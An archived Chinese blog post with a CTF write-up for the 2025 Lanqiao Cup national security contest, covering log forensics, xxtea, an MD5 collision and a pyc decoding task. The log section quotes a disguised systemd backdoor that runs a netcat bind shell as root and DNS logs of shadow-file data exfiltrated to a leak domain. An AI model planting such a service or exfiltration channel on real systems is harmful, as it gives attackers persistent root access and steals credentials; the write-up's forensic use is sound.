---
title: 蓝桥杯国赛网络安全赛道wp 2025
author: enoch
blog_name: ENOCH-lyn Blog
blog_url: https://enoch.host/
source_url: https://enoch.host/archives/lanqiao-National-competition-Network-security-wp-2025
published_at: '2025-06-21'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- wp
summary: 前言 平时用的台式机，这次用笔记本发现很多工具和环境没有，加上没怎么准备，打的很烂（毕竟我一个web手咋写全方向题嘛） 太惨淡了，wp仅供参考 log 查看日志，注意到 [Unit] Description=System Backdoor
  Service (Disguised) After=netw
license: 版权归原作者所有
content_hash: sha256:bad5d3c76a496323a88f665b363e29b1c1d54a69df08a1aad9e6a732adbe4f32
---

> **原文标题**：蓝桥杯国赛网络安全赛道wp 2025
> **作者 / 博客**：enoch（[ENOCH-lyn Blog](https://enoch.host/)）
> **原文链接**：<https://enoch.host/archives/lanqiao-National-competition-Network-security-wp-2025>
> **发布日期**：2025-06-21 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

发表于
*2025-06-21*

更新于
*2025-06-
29*

作者
*ENOCH*

*10~13 分钟*
阅读

## 前言

平时用的台式机，这次用笔记本发现很多工具和环境没有，加上没怎么准备，打的很烂（毕竟我一个web手咋写全方向题嘛）

太惨淡了，wp仅供参考

## **log**

查看日志，注意到

```
[Unit]
Description=System Backdoor Service (Disguised)
After=network.target
​
[Service]
Type=simple
ExecStart=/bin/sh -c "nc -lvp 31337 -e /bin/sh"
Restart=always
RestartSec=30
User=root
​
[Install]
WantedBy=multi-user.target
​
```

hidden_backdoor.service

```
Jun 15 02:40:15 dnsmasq[123]: query[A] CiAgICByb290Oio6MTk0Nzk6MDo5OTk5OTo3Ojo6.data.leak.ev from 192.168.42.77
Jun 15 02:40:17 dnsmasq[123]: query[A] CmRhZW1vbjoqOjE5NDc5OjA6OTk5OTk6Nzo6Ogph.data.leak.ev from 192.168.42.77
Jun 15 02:40:19 dnsmasq[123]: query[A] dHRhY2tlcjokNiRzZWNyZXQkZW5jcnlwdGVkcGFz.data.leak.ev from 192.168.42.77
Jun 15 02:40:21 dnsmasq[123]: query[A] c3dvcmQ6MTk0Nzk6MDo5OTk5OTo3Ojo6CiAgICA.data.leak.ev from 192.168.42.77
```

```
Jun 15 02:30:15 server sshd[5678]: Accepted password for attacker from 192.168.42.77 port 1337
```

`提交形式：flag{SSH用户名_IP_恶意服务名称(不包括后缀)_DNS域名(固定部分)}`

flag{attacker_192.168.42.77_hidden_backdoor_data.leak.ev}

## **xxtea**

![](./images/01.webp)

flag{4eb88a16-be48-4de2-ab2a-ed09a09ed386}

## **fastcoll**

`fastcoll_v1.0.0.5.exe -p 1.txt -o 3.bin 4.bin`

`1.txt内是gamelab`

```
Z2FtZWxhYgAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAEZ/l+RMGN7OBxohgBlBH0WNuz3HBKtRZkNSf32SlqJxORO20X5y7RcPKtNZ0qnHFvrtOMc7ZH3vkLfPJQwh47yz/9+DUZAqkzl8aEOn29N15pXxCg63YGLR9/TEXWFZokuR18IfWnLBo23Mj4+CRoQUEqlfV1nqzt7ZSNmqm2HD
​
Z2FtZWxhYgAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAEZ/l+RMGN7OBxohgBlBH0WNuz1HBKtRZkNSf32SlqJxORO20X5y7RcPKtNZ0inHFvrtOMc7ZH3vkLfPpQwh47yz/9+DUZAqkzl8aEOn29N15pXxig63YGLR9/TEXWFZokuR18IfWnLBo23Mj48CR4QUEqlfV1nqzt7ZSFmqm2HD
```

flag{57523dac-7544-49a4-8bdd-804549728454}

## **rand_pyc**

```
​
def decode():
    s = [
     4417023, 5690625, 9639225, 1327718, 4417023, 5085550, 5752075,
     9556690, 5240080, 6431679, 3428007, 3189766, 3438336, 5757818,
     3189766, 5690625, 4148389, 2254831, 6292433, 2122126, 5240080,
     6431679, 9488271, 2464675, 7216908, 5757818, 3189766, 5690625,
     3438336, 6431679, 2360475, 6002055, 5240080, 9040261, 8655414,
     9347278, 3438336, 2254831, 2122126, 5135281, 2360475, 9347278,
     4417023, 1327718, 3438336, 3448715, 9488271, 5501611, 5240080,
     5757818, 9488271, 5501611, 5240080, 9347278, 4148389, 1714134,
     9923116, 4267438, 4263793, 5752075, 2464675, 7777627, 6002055,
     3485900]
    for a in s:
        for i in "qazwsxedcrfvtgbnhyujmikolpQWERTYUIOPASDFGHJKLZXCVBNM1234567890_{}":
            random.seed(ord(i))
            if (a == random.randint(1000000, 9999999)):
                print(i, end="")
                break
​
decode()
```

ZmxhZ3szMGRlOTlmNC01MGQyLTlmOGYtMjg2OC1kY2ZhOWQ4MTQ4M2N9

flag{30de99f4-50d2-9f8f-2868-dcfa9d81483c}

> 如果只写出四题（共12题）能拿到国奖，考虑明年接着打，不然真有点不想打了，全栈神太多了
>
> 更何况，我的300块啊！！不对，是600块😭
>
> 后续：国三

[wp](/categories/wp)

[wp](/tags/wp)

许可协议:
[CC BY 4.0](https://creativecommons.org/licenses/by/4.0/)

分享

### 相关文章

[6月 7, 2026

#### 京麒CTF2026 Web 出题小记

这次出了ColorNote和NoteBoard两道题 依旧被非预期，，， ColorNote本意是打悬空标记注入，使用utf-16编码绕过谷歌浏览器限制 但被CSSLeak给非预期了，在12s的bot窗口内按位泄露token，，， 下次应该把token改长一点（ 以下是出题时写的WP： ColorN](/archives/jqctf-2026)

[5月 11, 2026

#### ACTF 2026 web 部分

CTF越来越没意思了，已经几乎纯AI了 AI越强就越要防AI，于是题目愈发变难，人类也无能为力，最后还是交给AI 至于人类何去何从？希腊奶 12307 看 Dockerfile： COPY --chmod=0600 --chown=root:root flag /flag
...
chown roo](/archives/actf-2026-web)

[3月 15, 2026

#### DesCTF 2026 WP

一个小队去打，最终是拿了三等奖（总榜第五） Misc infrared_code 题目给了一段智能电视遥控器的红外指令数据，以及一张电视输入界面的截图 先看红外数据，可以发现里面大量重复出现几类命令码。结合附件里的电视型号资料，可以把几个关键按键对上： 16 对应 Up](/archives/desctf-2026-wp)

[下一篇

MaltaCTF 2025 wp](/archives/maltactf-2025-wp)
[上一篇

bi0sCTF 2025 wp](/archives/bi0sctf-2025-wp)
